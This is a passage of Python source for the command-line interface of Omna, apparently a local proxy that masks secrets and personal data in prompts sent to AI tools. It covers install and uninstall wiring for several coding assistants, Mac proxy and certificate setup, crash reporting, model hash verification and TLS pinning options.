    if shutil.which("aider"):
        try:
            ch = aider.init(port)
            bits = []
            if ch["openai_base"]:
                bits.append(f"openai-api-base in {aider.conf_file()}")
            if ch["anthropic_base"]:
                bits.append(f"ANTHROPIC_BASE_URL in {aider.env_file()}")
            if bits:
                print(f"omna: aider wired — {' · '.join(bits)}")
        except OSError as e:
            print(f"omna: WARNING — could not wire aider ({e}); everything else continues")
    if shutil.which("codex"):
        try:
            ch = codex.init(codex.settings_file(), port)
            if ch["base_url"]:
                print(f"omna: Codex CLI wired via {codex.settings_file()}")
            elif ch.get("problem"):
                print(f"omna: WARNING — Codex CLI NOT wired: {ch['problem']}")
            xst = codex.status(codex.settings_file())
            if xst["base_url"] == f"{config.base_url(port)}/v1" and not xst["routed"]:
                print(f"omna: WARNING — Codex CLI is NOT protected: {xst['problem']}")
        except OSError as e:
            print(f"omna: WARNING — could not wire Codex CLI ({e}); everything else continues")
    if continue_dev.detected():
        try:
            ch = continue_dev.init(port)
            if ch["models_wired"]:
                print(f"omna: Continue wired — {', '.join(ch['models_wired'])} in {continue_dev.config_file()}")
        except OSError as e:
            print(f"omna: WARNING — could not wire Continue ({e}); everything else continues")


def _open_claude_code() -> int:
    """How many Claude Code windows are open on this computer."""
    try:
        out = subprocess.run(["pgrep", "-x", "claude"], capture_output=True, text=True, timeout=5).stdout
    except (OSError, subprocess.SubprocessError):
        return 0
    return len(out.split())


def cmd_init(a) -> int:
    rc = _init(a)
    # Bug 3 (1.20): the install line is also how people update, and it runs
    # `omna init` first. Whether or not the steps above finished, a copy of an
    # older version must not be left running.
    if _replace_older_service(a) and (_health(a.port) or {}).get("plugin") == config.plugin_version():
        print(f"omna: updated. Omna restarted, so version {config.plugin_version()} is running now.")
    return rc


def _init(a) -> int:
    # A (re)install starts a new session: the list of hidden values is emptied
    # (owner decisions 5-7). The Keychain keys stay (decision 17).
    config.end_session()
    # Item 14 (owner 2026-12-12): a short screen by default; `--details` prints
    # every step as before, the administrator commands included. Warnings and
    # failures always show.
    details = getattr(a, "details", False)
    say = print if details else (lambda *x, **k: None)
    path = claude_code.settings_file("project" if a.project else "user")
    via_system = sys.platform == "darwin" and not a.no_system
    ch = claude_code.init(path, a.port, system=via_system)
    say(f"omna: Claude Code wired via {path}")
    if ch["backup"]:
        say(f"      backup of your previous settings: {ch['backup']}")
    if claude_code.status(path)["via_system"]:
        say("      through the Mac-wide setting, so Claude Code's Remote Control keeps working  ·  SessionStart hook `omna ensure`")
    else:
        say(f"      env {claude_code.ENV_KEY}={config.base_url(a.port)}  ·  SessionStart hook `omna ensure`")
    with _quiet_unless(details):
        _auto_wire_other_tools(a.port)
        _pair_chrome()
    say("      other tools: export ANTHROPIC_BASE_URL / OPENAI_BASE_URL to the same address (SDKs).")
    sys_door_wired = sys.platform == "darwin" and not a.no_system
    if a.no_system:
        print("omna: Claude Code is wired. Mac-wide setting skipped (--no-system).")
    elif sys.platform == "darwin":
        from .mac import setup as mac_setup

        _system_door_on()
        cert = config.ca_dir() / "mitmproxy-ca-cert.pem"
        cert_before = cert.read_bytes() if cert.exists() else None
        if not details:
            print("omna: Omna needs your Mac password once, to set up your Mac "
                  "(`omna init --details` shows exactly what it runs).")
        with _quiet_unless(details):
            res = mac_setup.apply(api_port=a.port)
        if res.get("sudo_rc", 0) != 0:
            # #50: no terminal for the password, wrong password, or cancelled.
            # Nothing was installed, so nothing on this Mac is masked yet —
            # Claude Code included, since it goes through the same Mac-wide door.
            route = _mac_apps_route()
            if route and route[1]:
                # Row 37: set up before (an AI agent re-ran the install line): still on.
                # Bug 3 (1.20): that is an update, not a failure. It ended with exit
                # code 1 and told the person to open Terminal, with nothing left to do.
                print("omna: the Mac password step did not run (it needs the Terminal app). "
                      "Omna stays as it was set up before.")
                return 0
            print("omna: NOT finished — the Mac password step did not complete, so nothing is masked yet.")
            print("      Open the Terminal app, run `omna init`, and type your Mac password when asked.")
            return 1
        say("      Mac: system proxy + certificate installed — every AI app on this Mac is masked, not just Claude Code.")
        say("      Mac: a menu-bar icon now shows Omna's status — click it any time to see what's covered, pause, or export your proof report.")
        say("      Mac: quit the icon any time and re-open \"Omna Plugin\" from Spotlight — turn on its Launch at Login to skip that step.")
        if not details:
            print("      ✓ Claude Code   ✓ Mac apps   ·  Chrome: quit and reopen it once")
            print("      The O icon in the menu bar shows what Omna hides.")
        print("      To remove Omna, type `omna uninstall` — not dragging the app to the Trash.")
        if cert.exists() and cert.read_bytes() != cert_before and _open_claude_code():
            # Owner 2026-12-12: a Claude Code window open since before this
            # certificate trusts only the old one, and refuses Omna until restarted.
            print("      Restart your open Claude Code windows (`claude --resume` keeps the chat): "
                  "they don't know Omna's new certificate yet.")
        vs = res.get("vscode")
        if vs is not None:
            skip = vs.get("skipped")
            if vs.get("proxy") and not skip:
                say("      Mac: VS Code wired too — Copilot Chat, Cline, and similar extensions are masked.")
            elif skip:
                print(f"      Mac: WARNING — VS Code was NOT fully wired ({skip}); its AI chat may not be masked.")
    # Printed whether the Mac setup just ran or was intentionally skipped (--no-system
    # or a non-Mac platform); Claude Code is wired either way, which is the sense in
    # which Omna is "active" here.
    if sys_door_wired:
        print("Omna is active. Everything you send to an AI from this Mac is masked. `omna status` any time.")
    else:
        # No system-wide setup (Linux, or --no-system): only the wired coding tools are covered (B26).
        print("Omna is active for Claude Code and the other coding tools it wired. `omna status` any time.")
    from . import installping

    if installping.send_install():
        print("      counted one install at omna.dev (a random id + version, nothing else). "
              "Off: OMNA_NO_TELEMETRY=1.")
    return 0


@contextlib.contextmanager
def _quiet_unless(details: bool):
    """Item 14: hold a step's lines back on the short screen; its warnings
    and failures are still printed."""
    if details:
        yield
        return
    buf = io.StringIO()
    try:
        with contextlib.redirect_stdout(buf):
            yield
    finally:
        for line in buf.getvalue().splitlines():
            if "WARNING" in line or "NOT " in line:
                print(line)


def cmd_menubar(a) -> int:
    from . import menubar

    return menubar.run(a.port)


# What Omna made OUTSIDE its own folder in earlier versions (owner item 48,
# 2026-12-09), each with the plain words `omna uninstall` prints.
def _leftovers() -> list[tuple[Path, str]]:
    from . import smart as smart_models
    home = Path.home()
    return ([(p, "an old copy of the smart masking models") for p in smart_models.old_model_caches()]
            + [(home / "Library" / "Application Support" / "Omna", "the retired Mac app's search model"),
               (home / "Library" / "Caches" / "dev.omna.plugin.app", "the menu bar's web cache"),
               (home / "Library" / "WebKit" / "dev.omna.plugin.app", "the menu bar's web storage")])


def _remove_leftovers() -> list[str]:
    """Delete Omna's leftovers outside ~/.omna. Returns one plain line per
    folder deleted, or that could not be deleted."""
    lines = []
    for path, what in _leftovers():
        if not path.exists():
            continue
        try:
            shutil.rmtree(path)
            lines.append(f"omna: Deleted {_tilde(path)} ({what}).")
        except OSError as e:
            lines.append(f"omna: WARNING — could not delete {_tilde(path)} ({what}): {e}. Remove it by hand.")
    return lines


def _tilde(path: Path) -> str:
    s, home = str(path), str(Path.home())
    return "~" + s[len(home):] if s.startswith(home + os.sep) else s


def _remove_local_state() -> str | None:
    """Stop the proxy and delete everything Omna keeps on this computer
    (registry, receipts, settings, keys). Used where there is no Mac set-up
    to revert: uninstall used to leave all of it — the proxy still running,
    and registry.json with its real values still on disk — on Linux and
    Windows. Returns an error text when the folder could not be deleted."""
    from . import vault

    try:
        pid = int(config.pid_path().read_text().strip() or 0)
    except (OSError, ValueError):
        pid = 0
    if pid:
        try:
            os.kill(pid, signal.SIGTERM)
        except (ProcessLookupError, PermissionError):
            pass
        deadline = time.monotonic() + 2.0
        while time.monotonic() < deadline:
            try:
                os.kill(pid, 0)
            except (ProcessLookupError, PermissionError):
                break
            time.sleep(0.05)
    error = None
    home = config.home()
    try:
        receipts.keep_anchor()      # decision 17: the chain continues after a reinstall
    except Exception:  # noqa: BLE001 — never stop an uninstall
        pass
    if home.exists():
        try:
            shutil.rmtree(home)
        except OSError as e:
            error = str(e)
    vault.delete_key(vault.ACCOUNT)
    # The records key stays (decision 17).
    return error


def cmd_uninstall(a) -> int:
    # Both places `omna init` can have wired (it is run once per user, and
    # again with --project in a repo): un-wiring only the one named on this
    # command line left the other pointing at a proxy that is about to go.
    paths = [claude_code.settings_file("user")]
    project = claude_code.settings_file("project")
    if project not in paths and (a.project or project.exists() or project.with_name(project.name + ".omna-backup").exists()):
        paths.append(project)
    for path in paths:
        ch = claude_code.uninstall(path)
        print(f"omna: removed {'env var ' if ch['env'] else ''}{'hook ' if ch['hook'] else ''}{'backup file ' if ch['backup'] else ''}from {path}" if any(ch.values()) else f"omna: nothing to remove in {path}")
    ach = aider.uninstall()
    if ach["openai_base"] or ach["anthropic_base"]:
        print(f"omna: removed aider's Omna settings from {aider.conf_file()} / {aider.env_file()}")
    cch = codex.uninstall(codex.settings_file())
    if cch["base_url"]:
        print(f"omna: removed Codex CLI's Omna setting from {codex.settings_file()}")
    gone = extension_auth.unregister()
    if gone:
        print(f"omna: removed the Omna Chrome extension's link from {len(gone)} browser(s)")
    xch = continue_dev.uninstall()
    if xch["models_unwired"]:
        print(f"omna: removed Continue's Omna setting from {', '.join(xch['models_unwired'])}")
    # Decision 17 (owner 2026-12-07): on one computer the record file is
    # deleted with Omna — no copy in the home folder any more. The Keychain
    # keeps the key and the last record's fingerprint, so a reinstall
    # continues the same chain.
    # Before ~/.omna (which holds the install id) is deleted below.
    from . import installping

    installping.send_uninstall()
    rc = 0
    home = config.home()
    had_models = (home / "models").exists()
    if sys.platform == "darwin":
        from .mac import setup as mac_setup

        res = mac_setup.revert()
        print("      Mac: menu-bar app and Launch at Login removed.")
        # Say "removed" only for what was read back as gone (#49): the admin
        # step can fail partway, and it used to be reported as done anyway.
        proxy_left, cert_left = res.get("proxy_left", []), res.get("cert_left", False)
        if not proxy_left and not cert_left:
            print("      Mac: system proxy + certificate removed.")
        else:
            rc = 1
            from .mac import certs, netproxy

            for s in proxy_left:
                print(f"      Mac: WARNING — network service \"{s}\" still has Omna's system proxy setting on. Remove it by hand:")
                for line in netproxy.pac_off_commands([s]):
                    print(f"        sudo {line}")
            if cert_left:
                print(f"      Mac: WARNING — \"{certs.CA_NAME}\" is still in the System keychain. Remove it by hand:")
                print(f"        sudo {certs.delete_command()}")
        if not res.get("home_removed", True):
            rc = 1
            print(f"      Mac: WARNING — could not delete {config.home()} ({res['home_error']}); "
                  f"registry/receipts may still hold real values, remove it by hand.")
    else:
        err = _remove_local_state()
        if err:
            rc = 1
            print(f"omna: WARNING — could not delete {config.home()} ({err}); "
                  f"registry/receipts may still hold real values, remove it by hand.")
    # Owner item 48 (2026-12-09): say plainly what was deleted and what was kept.
    if not home.exists():
        print(f"omna: Deleted {_tilde(home)} — Omna's settings, records, the list of hidden values"
              + (" and the smart masking models." if had_models else "."))
    for line in _remove_leftovers():
        print(line)
    print("omna: Kept: the proof key and the last record's fingerprint in the Keychain, so a reinstall "
          "continues the same record chain. Reports you saved elsewhere are not touched.")
    # Last: the program itself (owner 2026-12-25: one command, and the last
    # line names no second one).
    place = "Mac" if sys.platform == "darwin" else "computer"
    if rc:
        # Kept on purpose: with the program gone, nothing could finish the job.
        print("omna: Omna is NOT fully removed yet. Fix the lines above, then run `omna uninstall` again.")
        return rc
    state, detail = _remove_program()
    if state == "removed":
        print(f"omna: Omna is removed from this {place}.")
    elif state == "kept":
        print(f"omna: Omna no longer masks anything on this {place}. This copy was not put here by the "
              f"install line, so its files stay where they are: {detail}")
    else:
        rc = 1
        print(f"omna: WARNING — Omna no longer masks anything on this {place}, but its program could not be "
              f"removed ({detail}).")
    return rc


def _remove_program() -> tuple[str, str]:
    """Delete the program this command is. ("removed", "") when it is gone;
    ("kept", where) for a copy the install line did not make (a developer's
    checkout, another tool that uses omna-plugin); ("failed", why)."""
    prefix = Path(sys.prefix).resolve()       # resolved: the links below are compared resolved too
    if getattr(sys, "frozen", False):
        # The Homebrew build: Homebrew put it there, so Homebrew removes it.
        brew = shutil.which("brew")
        if not brew:
            return "failed", "Homebrew was not found; remove Omna with Homebrew"
        done = subprocess.run([brew, "uninstall", "omna"], capture_output=True, text=True, check=False)
        return ("removed", "") if done.returncode == 0 else (
            "failed", "Homebrew said: " + ((done.stderr or done.stdout).strip().splitlines() or ["no reason given"])[-1])
    try:
        import tomllib
        tool = tomllib.loads((prefix / "uv-receipt.toml").read_text(encoding="utf-8")).get("tool", {})
    except (OSError, ValueError):
        return "kept", str(prefix)
    if [r.get("name") for r in tool.get("requirements", [])] != ["omna-plugin"]:
        return "kept", str(prefix)
    try:
        # What `uv tool uninstall omna-plugin` does: the `omna` command's link, then its folder.
        # shortcut: where uv copies the command instead of linking it (Windows), the copy stays; unlink it when Omna ships there.
        for entry in tool.get("entrypoints", []):
            link = Path(entry.get("install-path", ""))
            if link.is_symlink() and prefix in link.resolve().parents:
                link.unlink()
        shutil.rmtree(prefix)
    except OSError as e:
        return "failed", f"{e}; delete {prefix} by hand"
    return "removed", ""


def cmd_tools(a) -> int:
    pol = Policy.load()
    if not pol.tools:
        print("omna: no tools configured")
        return 0
    for name, state in sorted(pol.tools.items()):
        print(f"{name:<15} {state}")
    return 0


# The tools `omna enable` / `omna disable` know. "cursor" only records the choice
# (README); any other word is a typo, never silently "on" (reviewer F11, 2026-12-12).
KNOWN_TOOLS = ("claude-code", "aider", "codex", "continue", "cursor")


def _set_tool(a, state: str) -> int:
    pol = Policy.load()
    if a.tool not in KNOWN_TOOLS and a.tool not in pol.tools:
        import difflib
        near = difflib.get_close_matches(a.tool, KNOWN_TOOLS, n=1, cutoff=0.5)
        print(f"omna: {a.tool!r} is not a tool Omna knows."
              + (f" Did you mean {near[0]!r}?" if near else "")
              + f" Tools: {', '.join(KNOWN_TOOLS)}", file=sys.stderr)
        return 2
    pol.tools[a.tool] = state
    if a.tool == "claude-code":
        path = claude_code.settings_file("user")
        if state == "on":
            claude_code.init(path, a.port, system=sys.platform == "darwin" and bool(pol.doors.get("system")))
        else:
            claude_code.uninstall(path)
    elif a.tool == "aider":
        if state == "off":
            aider.uninstall()
        elif shutil.which("aider"):
            aider.init(a.port)
        else:
            print("omna: aider not found on PATH — install it first, then `omna enable aider`")
            return 1
    elif a.tool == "codex":
        path = codex.settings_file()
        if state == "off":
            codex.uninstall(path)
        elif shutil.which("codex"):
            ch = codex.init(path, a.port)
            xst = codex.status(path)
            if ch.get("problem") or not xst["routed"]:
                print(f"omna: WARNING — Codex CLI is NOT protected: {ch.get('problem') or xst['problem']}")
        else:
            print("omna: codex not found on PATH — install it first, then `omna enable codex`")
            return 1
    elif a.tool == "continue":
        if state == "off":
            continue_dev.uninstall()
        elif continue_dev.detected():
            continue_dev.init(a.port)
        else:
            print(f"omna: no Continue config found at {continue_dev.config_file()} — "
                  f"run Continue at least once (it creates this file itself), then `omna enable continue`")
            return 1
    _save_policy(pol, a)
    print(f"omna: {a.tool} → {state}")
    return 0


def cmd_enable(a) -> int:
    return _set_tool(a, "on")


def cmd_disable(a) -> int:
    return _set_tool(a, "off")


def cmd_apps(a) -> int:
    pol = Policy.load()
    if not pol.apps:
        print("omna: no apps configured (default action for every app is mask)")
        return 0
    for name, action in sorted(pol.apps.items()):
        print(f"{name:<24} {action}")
    return 0


def cmd_bypass(a) -> int:
    pol = Policy.load()
    pol.set_app(a.name, "bypass")
    _save_policy(pol, a)
    print(f'omna: {a.name!r} → bypass (never masked; no record)')
    return 0


def cmd_capture(a) -> int:
    pol = Policy.load()
    if a.name not in pol.deep_apps:
        pol.deep_apps.append(a.name)
    pol.doors["deep"] = True
    _save_policy(pol, a)
    print(f'omna: {a.name!r} → captured even though it ignores the system proxy')
    return 0


def cmd_hosts(a) -> int:
    pol = Policy.load()
    if a.action is None:
        for h in pol.hosts:
            print(h)
        return 0
    if not a.host:
        print("omna: `omna hosts add|remove HOST` needs a HOST", file=sys.stderr)
        return 1
    if a.action == "add":
        pol.add_host(a.host)
        _save_policy(pol, a)
        print(f"omna: added {a.host}")
    else:
        pol.remove_host(a.host)
        _save_policy(pol, a)
        print(f"omna: removed {a.host}")
    return 0


def cmd_enroll(a) -> int:
    pol = Policy.load()
    if a.forget:
        pol.unenroll()
        pol.save()
        print("omna: this machine is no longer tagged with an organisation or department.")
        return 0
    if not a.org and not a.dept:
        if pol.org or pol.dept:
            print(f"organisation: {pol.org or '(none)'}")
            print(f"department:   {pol.dept or '(none)'}")
            print(f"device id:    {pol.device_id or '(none)'}")
        else:
            print("omna: this machine is not enrolled.")
            print("  omna enroll --org \"Acme Inc\" --dept engineering")
        return 0
    pol.enroll(org=a.org or "", dept=a.dept or "")
    pol.save()
    print(f"omna: enrolled as {pol.org or '(no org)'} / {pol.dept or '(no department)'} (device {pol.device_id}).")
    print("  Nothing is sent anywhere. `omna report --export FILE` writes a counts-only file you can hand in.")
    return 0


def _open_page(a, page: str, name: str) -> int:
    """Open one of the pages the daemon serves in the browser. It has to be
    running: say so plainly rather than opening a dead tab. The page is
    token-protected (#134); the token lives in a 0600 file."""
    import webbrowser

    if not _health(a.port):
        print("omna: the proxy isn't running, so there's nothing to show yet.", file=sys.stderr)
        print("  start it with `omna start -d`, then run this again.", file=sys.stderr)
        return 1
    url = f"{config.base_url(a.port)}/omna/{page}#k={config.dashboard_token()}"
    print(f"omna: opening the {name} on {config.base_url(a.port)}")
    if not webbrowser.open(url):
        print(f"  (couldn't open a browser — paste this in yourself: {url})")
    return 0


def cmd_dashboard(a) -> int:
    return _open_page(a, "dashboard", "dashboard")


def cmd_mappings(a) -> int:
    """Every value Omna has masked, real values hidden until clicked."""
    return _open_page(a, "mappings", "mappings review screen")


def cmd_receipts(a) -> int:
    """One line per message you sent, never a real value."""
    return _open_page(a, "receipts", "Receipts page")


def cmd_report(a) -> int:
    from . import report

    if getattr(a, "merge", None):
        shares = []
        for path in a.merge:
            try:
                shares.append(json.loads(Path(path).read_text()))
            except FileNotFoundError:
                print(f"omna: no such file: {path}", file=sys.stderr)
                return 1
            except json.JSONDecodeError as e:
                print(f"omna: {path} is not valid JSON ({e})", file=sys.stderr)
                return 1
        try:
            merged = report.merge(shares)
        except ValueError as e:
            print(f"omna: {e}", file=sys.stderr)
            return 1
        print(report.to_json(merged) if a.json else report.render_merge_text(merged))
        return 0

    d = report.build(days=a.days)
    if getattr(a, "export", None):
        payload = report.share(d)
        if not payload["org"] and not payload["dept"]:
            print(
                "omna: this machine isn't enrolled, so the export has no organisation or department.\n"
                "  Run `omna enroll --org \"Acme Inc\" --dept engineering` first if it should be grouped.",
                file=sys.stderr,
            )
        Path(a.export).write_text(report.to_json(payload) + "\n")
        print(f"omna: counts-only export written to {a.export}")
        return 0
    if a.json:
        print(report.to_json(d))
        return 0
    if a.html:
        page = report.render_html(d)
        with open(a.html, "w", encoding="utf-8") as f:
            f.write(page)
        print(f"omna: report written to {a.html}")
        return 0
    print(report.render_text(d))
    return 0


def cmd_crash(a) -> int:
    """What broke on THIS machine, and who (if anyone) has seen it.

    The local copy is always the source of truth: sending never deletes it, so
    the person can check afterwards exactly what left.
    """
    from . import crashsend

    if a.always or a.never:
        crashlog.remember_choice(bool(a.always))
        if a.always:
            n = crashsend.send_pending()
            print(f"omna: crash reports will be sent automatically."
                  + (f" Sent {n} pending." if n else ""))
        else:
            print("omna: crash reports will never be sent. They stay in "
                  f"{crashlog.path()} for you to read.")
        return 0

    if a.clear:
        crashlog.clear()
        print("omna: crash log cleared.")
        return 0

    rows = crashlog.tail(200)
    if not rows:
        print("omna: no crashes recorded. Nothing has been sent anywhere.")
        return 0

    if a.show or a.issue:
        n = a.show or len(rows)
        if not 1 <= n <= len(rows):
            print(f"omna: there are {len(rows)} crashes; pick 1..{len(rows)}", file=sys.stderr)
            return 1
        row = rows[n - 1]
        if a.issue:
            url = crashlog.issue_url(row)
            print("omna: this opens a GitHub issue pre-filled with the report below.")
            print("      It is already masked, and it is exactly what you see here — nothing")
            print("      is collected again at send time. Close the tab to send nothing.\n")
            _print_crash(row)
            if sys.platform == "darwin":
                subprocess.run(["open", url], check=False)
                print("\nomna: opened your browser. Review it before you submit.")
            else:
                print(f"\n{url}")
            return 0
        _print_crash(row)
        return 0

    if a.send:
        pending = crashlog.unsent()
        if not pending:
            print("omna: nothing pending — everything here has already been sent.")
            return 0
        n = crashsend.send_now(pending)
        if n:
            print(f"omna: sent {n} report(s). Your local copy is unchanged — `omna crash` still shows them.")
            return 0
        print("omna: could not reach omna.dev; nothing was sent. It stays pending and will retry.",
              file=sys.stderr)
        return 1

    print(f"{'#':>3}  {'when':<20} {'where':<12} {'sent':<5} what")
    for i, r in enumerate(rows, 1):
        ts = str(r.get("ts", ""))[:19].replace("T", " ")
        sent = "yes" if r.get("sent") else "no"
        print(f"{i:>3}  {ts:<20} {str(r.get('where',''))[:12]:<12} {sent:<5} {r.get('error','')}")

    pol = Policy.load()
    setting = {"on": "sent automatically", "off": "never sent",
               "unset": "not sent — you have not been asked yet"}[pol.crash_reports]
    print(f"\nStored in {crashlog.path()}, masked by Omna's own engine before it was written.")
    print(f"Right now these are: {setting}.")
    print("  omna crash --show N   read one in full")
    print("  omna crash --send     send the pending ones now")
    print("  omna crash --always / --never   change the answer")
    print("  omna crash --issue    open a pre-filled GitHub issue instead")
    return 0


def _print_crash(r: dict) -> None:
    print(f"when:     {r.get('ts')}")
    print(f"where:    {r.get('where')}")
    print(f"error:    {r.get('error')}")
    print(f"message:  {r.get('message')}")
    print(f"versions: plugin {r.get('plugin')} · engine {r.get('engine')} · Python {r.get('python')} · {r.get('os')}")
    print("trace:")
    for f in r.get("traceback", []):
        print(f"    {f.get('file')}:{f.get('line')} in {f.get('fn')}")


def cmd_verify_model(a) -> int:
    """Re-hash the on-device Contextual model and compare it to what this
    engine was built against (#135).

    The model is the thing that decides what counts as private data, so a
    swapped one could simply stop detecting. This is the command a security
    review runs; it does the full hash every time, never a cached answer.
    """
    import omna_pii_mask

    if not hasattr(omna_pii_mask, "verify_model"):
        print("omna: this engine build has no model verification "
              f"(engine {omna_pii_mask.version()}). Upgrade the engine wheel to use it.", file=sys.stderr)
        return 1
    try:
        from . import smart as smart_models

        rows = smart_models.verify_models()
    except TypeError:  # an engine wheel older than the two-model one (< 0.2.17)
        rows = [{**r, "model": "openai-privacy-filter"} for r in omna_pii_mask.verify_model()]
    missing = [r for r in rows if r["detail"] == "not downloaded"]
    bad = [r for r in rows if not r["ok"] and r not in missing]
    for r in rows:
        mark = "ok  " if r["ok"] else "FAIL"
        print(f"{mark}  {r['model']:<15} {r['file']:<24} {r['detail']}")
    if len(missing) == len(rows):
        print("\nomna: the smart models aren't downloaded yet — nothing to verify. They arrive on the first\n"
              "      `--smart` run, and every file is checked against its pinned hash as it streams in.")
        return 0
    if bad:
        print(f"\nomna: {len(bad)} file(s) FAILED. That means a model on this machine is not the one\n"
              "      Omna was built against. Delete the model cache and let it download again.")
        return 1
    print("\nomna: every model file matches the hash this engine was built against.")
    return 0


def cmd_tls(a) -> int:
    """Show or change how Omna verifies the AI provider on the way OUT.

    Worth a command of its own because this is the leg people forget: Omna
    opens your request, so if something could impersonate the provider to
    Omna, it would receive a masked prompt AND your real API key.
    """
    from . import upstream_tls

    pol = Policy.load()

    if a.action == "strict" or a.action == "default":
        pol.tls_strict = (a.action == "strict")
        _save_policy(pol, a)
        if pol.tls_strict:
            print("omna: providers are now verified against the certifi bundle, not this\n"
                  "      machine's trust store — so the certificate `omna init` installed for\n"
                  "      the inbound side cannot vouch for a provider on the outbound side.")
        else:
            print("omna: back to the default — providers are verified against this machine's trust store.")
        return 0

    if a.action == "pin":
        if not a.host:
            print("omna: which host? e.g. `omna tls pin api.anthropic.com`", file=sys.stderr)
            return 1
        host = a.host.lower()
        try:
            pins = upstream_tls.fetch_pins(host)
        except OSError as e:
            print(f"omna: could not reach {host}: {e}", file=sys.stderr)
            return 1
        if not pins:
            print(f"omna: {host} presented no certificate to pin", file=sys.stderr)
            return 1
        print(f"omna: {host} is currently presenting these public keys, leaf first:")
        for i, pin in enumerate(pins):
            print(f"  [{i}] {pin}" + ("   <- leaf (rotates most often)" if i == 0 else
                                      "   <- intermediate (safer to pin)"))
        if not a.save:
            print("\nNothing was saved. Add `--save` to pin, and read this first:")
            print("  Pinning means Omna REFUSES to send if the certificate stops matching.")
            print("  Providers rotate certificates. When they do, you must run this again")
            print("  or Omna will stop working against that host. Pin the intermediate if")
            print("  you can — it survives leaf rotation.")
            return 0
        pol.tls_pins[host] = pins
        _save_policy(pol, a)
        print(f"\nomna: pinned {len(pins)} key(s) for {host}. Remove with `omna tls unpin {host}`.")
        return 0

    if a.action == "unpin":
        if not a.host:
            print("omna: which host?", file=sys.stderr)
            return 1
        if pol.tls_pins.pop(a.host.lower(), None) is None:
            print(f"omna: {a.host} was not pinned")
            return 0
        _save_policy(pol, a)
        print(f"omna: unpinned {a.host}")
        return 0

    # no action: show the state
    mode = "strict (certifi bundle)" if pol.tls_strict else "this machine's trust store (default)"
    print(f"outbound verification: {mode}")
    if pol.tls_pins:
        print("pinned hosts:")
        for host, pins in sorted(pol.tls_pins.items()):
            print(f"  {host}: {len(pins)} key(s)")
        print("\nA pinned host stops working if its certificate rotates. Re-run")
        print("`omna tls pin <host> --save` when that happens.")
    else:
        print("pinned hosts: none  (pinning is off by default: a pin nobody keeps up to date breaks your AI tool when the provider changes its certificate)")
    print("\n  omna tls strict          verify providers against certifi, not your trust store")
    print("  omna tls default         back to your machine's trust store")
    print("  omna tls pin HOST        show the live keys for HOST (add --save to pin them)")
    print("  omna tls unpin HOST      remove a pin")
    return 0


def cmd_welcome(a) -> int:
    from . import smart as smart_models
    from . import welcome

    welcome.show(MAIN_COMMANDS, mac=sys.platform == "darwin", chrome=a.chrome, claude_code=a.claude_code,
                 new_window=a.new_window, smart=Policy.load().smart == "on",
                 privacy_filter=smart_models.PRIVACY_FILTER in smart_models.models_here())
    return 0


def cmd_version(a) -> int:
    from .engine import engine_version
    from .proxy import __version__

    print(f"omna-plugin {__version__} (engine {engine_version()})")
    return 0


# The 9 main commands, in the owner's words (2026-12-25): ONE list, printed by
# `omna help` and by the welcome screen after install. Every other command
# keeps working; `omna help all` lists them all.
MAIN_COMMANDS = (
    ("omna status", "Is Omna on, and what is protected?"),
    ("omna report", "Your proof report: what was hidden"),
    ("omna log", "The latest records"),
    ('omna allow "WORD"', "Never hide: leave this word or value visible"),
    ('omna mask-always "WORD"', "Always mask: hide this word or value every time"),
    ("omna smart on|off", "Smart masking on or off (for work about people)"),
    ("omna stop", "Turn Omna off"),
    ("omna start -d", "Turn Omna back on"),
    ("omna uninstall", "Remove Omna and its data from this Mac"),
)


class _Parser(argparse.ArgumentParser):
    """`--help` keeps working on every command, but no screen names it
    (owner 2026-12-25: people see only `omna help`)."""

    def __init__(self, *args, **kw):
        super().__init__(*args, **{**kw, "add_help": False})
        self.add_argument("-h", "--help", action="help", help=argparse.SUPPRESS)


def build_parser() -> argparse.ArgumentParser:
    p = _Parser(prog="omna", description="Omna — mask secrets and PII before a prompt leaves your machine.")
    sub = p.add_subparsers(dest="cmd", required=True, metavar="COMMAND")

    def add_port(sp):
        sp.add_argument("--port", type=int, default=config.DEFAULT_PORT)

    s = sub.add_parser("start", help="run the masking proxy"); add_port(s)
    s.add_argument("-d", "--daemon", action="store_true", help="run in the background")
    s.add_argument("--smart", action="store_true", help="also run the on-device smart models (L3), chosen automatically; catches names written in sentences")
    s.add_argument("--no-restore-secrets", action="store_true", help="redact secrets for good (engine default) instead of numbered tokens restored locally; breaks edits to lines that contain a key. Saved: stays on after a restart")
    s.add_argument("--restore-secrets", action="store_true", help="undo --no-restore-secrets (saved)")
    s.set_defaults(fn=cmd_start)
    s = sub.add_parser("stop", help="stop the background proxy"); add_port(s); s.set_defaults(fn=cmd_stop)
    s = sub.add_parser("restart-worker", help="internal: finishes a restart even if the command that asked for it is killed"); add_port(s)
    s.add_argument("--smart", action="store_true"); s.add_argument("--no-restore-secrets", action="store_true")
    s.set_defaults(fn=cmd_restart_worker)
    s = sub.add_parser("ensure", help="start the background proxy if needed"); add_port(s)
    s.add_argument("--smart", action="store_true"); s.set_defaults(fn=cmd_ensure)
    s = sub.add_parser("status", help="is Omna protecting me? (--details: the full screen)"); add_port(s)
    s.add_argument("--details", action="store_true", help="the full technical screen")
    s.set_defaults(fn=cmd_status)
    s = sub.add_parser("log", help="show local receipts")
    s.add_argument("-n", type=int, default=None,
                   help="show the last N receipts (default: 20, or every receipt in the --since/--until window)")
    s.add_argument("--since", type=_log_date, metavar="YYYY-MM-DD",
                   help="only receipts on or after this local date")
    s.add_argument("--until", type=_log_date, metavar="YYYY-MM-DD",
                   help="only receipts on or before this local date")
    s.add_argument("--verify", action="store_true",
                   help="check the hash chain; with --json, list every bad receipt")
    s.add_argument("--json", action="store_true",
                   help="print receipts as JSON lines, or with --verify one JSON summary")
    s.set_defaults(fn=cmd_log)
    s = sub.add_parser("mask", help="mask a piece of text, or `mask app NAME` to set an app's action to mask")
    s.add_argument("text", nargs="*"); s.add_argument("--smart", action="store_true"); s.add_argument("--counts", action="store_true")
    s.add_argument("--explain", action="store_true", help="say what was caught, and why a value was left alone")
    s.add_argument("--realistic", action="store_true", help="show the realistic style instead of numbered tokens")
    add_port(s)
    s.set_defaults(fn=cmd_mask)
    s = sub.add_parser("style", help="how a masked value is written: a numbered token (default) or a realistic fake value")
    s.add_argument("value", nargs="?", choices=list(STYLES),
                   help="tokens (default, every door) or realistic (browser only)")
    add_port(s); s.set_defaults(fn=cmd_style)
    s = sub.add_parser("smart", help="smart masking on/off (catches names and addresses written in sentences)")
    s.add_argument("state", nargs="?", choices=["on", "off"]); add_port(s); s.set_defaults(fn=cmd_smart)
    s = sub.add_parser("privacy-filter", help="the OpenAI privacy-filter model on/off (off by default: faster, less memory)")
